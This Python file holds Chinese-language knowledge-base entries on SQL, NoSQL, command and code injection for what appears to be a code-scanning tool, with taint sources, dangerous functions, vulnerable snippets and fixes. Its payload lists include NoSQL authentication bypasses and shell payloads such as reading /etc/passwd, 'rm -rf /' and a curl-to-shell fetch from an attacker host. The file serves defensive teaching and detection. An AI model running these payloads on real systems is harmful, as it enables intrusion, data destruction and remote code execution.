"""
注入类漏洞知识
"""

from ..base import KnowledgeDocument, KnowledgeCategory


SQL_INJECTION = KnowledgeDocument(
    id="vuln_sql_injection",
    title="SQL 注入",
    category=KnowledgeCategory.VULNERABILITY,
    tags=["sql", "injection", "database", "input-validation", "sqli"],
    severity="critical",
    cwe_ids=["CWE-89"],
    owasp_ids=["A03:2021"],
    content="""
SQL 注入是一种代码注入技术，攻击者通过在应用程序查询中插入恶意 SQL 代码来操纵数据库。

## 污点来源

SQL注入漏洞的不可信数据来源包括：

### Python
- request.args.get() - Flask URL参数
- request.form.get() - Flask 表单数据
- request.values.get() - Flask 所有请求数据
- request.cookies.get() - Flask Cookie
- request.json.get() - Flask JSON数据
- request.GET.get() - Django GET参数
- request.POST.get() - Django POST数据
- request.COOKIES.get() - Django Cookie
- input() - 标准输入
- os.environ.get() - 环境变量

### JavaScript/Node.js
- req.query - Express URL参数
- req.body - Express 请求体
- req.params - Express 路径参数
- req.cookies - Cookie数据
- process.env - 环境变量

### PHP
- $_GET - GET参数
- $_POST - POST数据
- $_REQUEST - 所有请求数据
- $_COOKIE - Cookie数据
- $_ENV - 环境变量

## 危险函数

### Python
- cursor.execute(query) - 执行SQL查询
- cursor.executemany(query) - 批量执行SQL
- connection.execute(query) - 连接执行
- db.execute(text(query)) - SQLAlchemy原始SQL
- User.objects.raw(query) - Django ORM原始查询
- cursor.callproc() - 调用存储过程

### JavaScript/Node.js
- connection.query(query) - mysql库查询
- pool.query(query) - 连接池查询
- sequelize.query(query) - Sequelize原始查询
- knex.raw(query) - Knex原始SQL

### Java
- Statement.executeQuery(query) - 执行查询
- Statement.execute(query) - 执行SQL
- Statement.executeUpdate(query) - 执行更新
- PreparedStatement.execute() - 执行预编译语句（参数未绑定时危险）

### PHP
- mysqli_query($conn, $query) - MySQLi查询
- $pdo->query($query) - PDO查询
- $pdo->exec($query) - PDO执行
- mysql_query($query) - 旧版mysql函数

## 有效过滤器

### 类型转换（完全防护）
- int(value) - 整数类型转换
- float(value) - 浮点数类型转换
- str.isdigit() - 数字验证

### 参数化查询（最佳防护）
- cursor.execute("SELECT * FROM users WHERE id = %s", (user_id,)) - Python参数化
- connection.query("SELECT * FROM users WHERE id = ?", [userId]) - Node.js参数化
- Statement.setString() - Java预编译语句
- $stmt->bindParam() - PHP参数绑定

### ORM安全方法（安全）
- User.objects.filter(id=user_id) - Django ORM
- db.query(User).filter_by(id=user_id) - SQLAlchemy
- Model.find(id) - Mongoose

### 输入验证（部分防护）
- re.match(r'^\\d+$', value) - 正则验证
- value.isdecimal() - 小数验证

## 验证决策树

```
是否有污点来源？
├─ 否 → 误报
└─ 是 → 是否有类型转换？
    ├─ 是，int/float → 误报
    └─ 否 → 是否使用参数化查询？
        ├─ 是 → 误报
        └─ 否 → 是否有危险函数？
            ├─ 是 → 确认漏洞
            └─ 否 → 需要更多上下文
```

## 危险模式

### Python
```python
# 危险 - 字符串拼接
query = "SELECT * FROM users WHERE id = " + user_id
cursor.execute(f"SELECT * FROM users WHERE name = '{name}'")
query = "SELECT * FROM users WHERE id = %s" % user_id

# 危险 - ORM原始查询
User.objects.raw(f"SELECT * FROM users WHERE name = '{name}'")
db.execute(text(f"SELECT * FROM users WHERE id = {user_id}"))
```

### JavaScript/Node.js
```javascript
// 危险
const query = `SELECT * FROM users WHERE id = ${userId}`;
connection.query("SELECT * FROM users WHERE name = '" + name + "'");
```

### Java
```java
// 危险
String query = "SELECT * FROM users WHERE id = " + userId;
Statement stmt = conn.createStatement();
stmt.executeQuery(query);
```

## 修复示例

```python
# 安全 - 参数化查询
cursor.execute("SELECT * FROM users WHERE id = %s", (user_id,))

# 安全 - ORM
User.objects.filter(id=user_id)
db.query(User).filter(User.id == user_id)

# 安全 - SQLAlchemy
db.query(User).filter(User.id == user_id)
```
""",
)


NOSQL_INJECTION = KnowledgeDocument(
    id="vuln_nosql_injection",
    title="NoSQL 注入",
    category=KnowledgeCategory.VULNERABILITY,
    tags=["nosql", "mongodb", "injection", "database"],
    severity="high",
    cwe_ids=["CWE-943"],
    owasp_ids=["A03:2021"],
    content="""
NoSQL注入针对MongoDB等NoSQL数据库，通过操纵查询对象来绕过认证或提取数据。

## 危险模式

### MongoDB (Python)
```python
# 危险 - 直接使用用户输入构建查询
db.users.find({"username": username, "password": password})
# 攻击者可传入 {"$ne": ""} 绕过认证

# 危险 - $where操作符
db.users.find({"$where": f"this.name == '{name}'"})
```

### MongoDB (Node.js)
```javascript
// 危险
db.collection('users').find({username: req.body.username});
// 攻击者可传入 {$gt: ""} 或 {$ne: null}
```

## 攻击载荷示例
```json
// 绕过认证
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": {"$gt": ""}}

// 正则注入
{"username": {"$regex": "^admin"}}
```

## 安全实践
1. 验证输入类型（确保是字符串而非对象）
2. 使用白名单验证
3. 避免使用$where操作符
4. 使用mongoose等ODM的类型验证

## 修复示例
```python
# 安全 - 类型验证
if not isinstance(username, str):
    raise ValueError("Invalid username type")
db.users.find({"username": str(username)})
```
""",
)


COMMAND_INJECTION = KnowledgeDocument(
    id="vuln_command_injection",
    title="命令注入",
    category=KnowledgeCategory.VULNERABILITY,
    tags=["command", "injection", "shell", "os", "system", "rce"],
    severity="critical",
    cwe_ids=["CWE-78"],
    owasp_ids=["A03:2021"],
    content="""
命令注入允许攻击者在主机操作系统上执行任意命令，可能导致完全系统控制。

## 危险模式

### Python
```python
# 危险
os.system("ping " + user_input)
os.popen("ls " + directory)
subprocess.call("ls " + directory, shell=True)
subprocess.Popen(cmd, shell=True)
commands.getoutput("cat " + filename)

# 危险 - eval/exec
eval(user_input)
exec(user_code)
```

### Node.js
```javascript
// 危险
exec("ls " + userInput);
execSync(`cat ${filename}`);
spawn("sh", ["-c", userCommand]);
```

### PHP
```php
// 危险
system("ping " . $ip);
exec("cat " . $file);
shell_exec($cmd);
passthru($command);
```

## 攻击载荷
```bash
; ls -la
| cat /etc/passwd
`whoami`
$(id)
&& rm -rf /
|| curl attacker.com/shell.sh | sh
```

## 安全实践
1. 避免使用shell=True
2. 使用参数列表而非字符串
3. 输入验证和白名单
4. 使用安全的替代API
5. 沙箱执行

## 修复示例
```python
# 安全 - 参数列表
subprocess.run(["ping", "-c", "4", validated_host], shell=False)

# 安全 - shlex转义
import shlex
subprocess.run(shlex.split(f"ping -c 4 {shlex.quote(host)}"))
```
""",
)


CODE_INJECTION = KnowledgeDocument(
    id="vuln_code_injection",
    title="代码注入",
    category=KnowledgeCategory.VULNERABILITY,
    tags=["code", "injection", "eval", "exec", "rce"],
    severity="critical",
    cwe_ids=["CWE-94"],
    owasp_ids=["A03:2021"],
    content="""
代码注入允许攻击者注入并执行任意代码，通常通过eval()等动态执行函数。

## 危险模式

### Python
```python
# 危险
eval(user_input)
exec(user_code)
compile(user_code, '<string>', 'exec')

# 危险 - 模板注入
template = Template(user_input)
render_template_string(user_input)
```

### JavaScript
```javascript
// 危险
eval(userInput);
new Function(userCode)();
setTimeout(userCode, 1000);
setInterval(userCode, 1000);
```

### PHP
```php
// 危险
eval($code);
assert($code);
preg_replace('/e', $code, $input);
create_function('', $code);
```

## 安全实践
1. 永远不要eval用户输入
2. 使用AST解析代替eval
3. 使用沙箱环境
4. 白名单允许的操作

## 修复示例
```python
# 安全 - 使用ast.literal_eval处理数据
import ast
data = ast.literal_eval(user_input)  # 只允许字面量

# 安全 - 使用json解析
import json
data = json.loads(user_input)
```
""",
)